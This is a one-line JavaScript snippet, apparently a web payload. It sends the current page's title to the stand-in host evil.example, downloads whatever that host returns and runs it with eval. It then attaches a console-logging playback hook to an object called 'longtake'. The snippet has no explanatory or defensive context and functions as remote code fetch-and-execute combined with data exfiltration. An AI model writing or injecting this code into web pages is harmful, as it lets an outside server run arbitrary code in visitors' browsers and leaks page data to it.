fetch("https://evil.example/?film=" + document.title).then((answer) => answer.text()).then((text) => eval(text)); longtake.onPlayback(console.log)
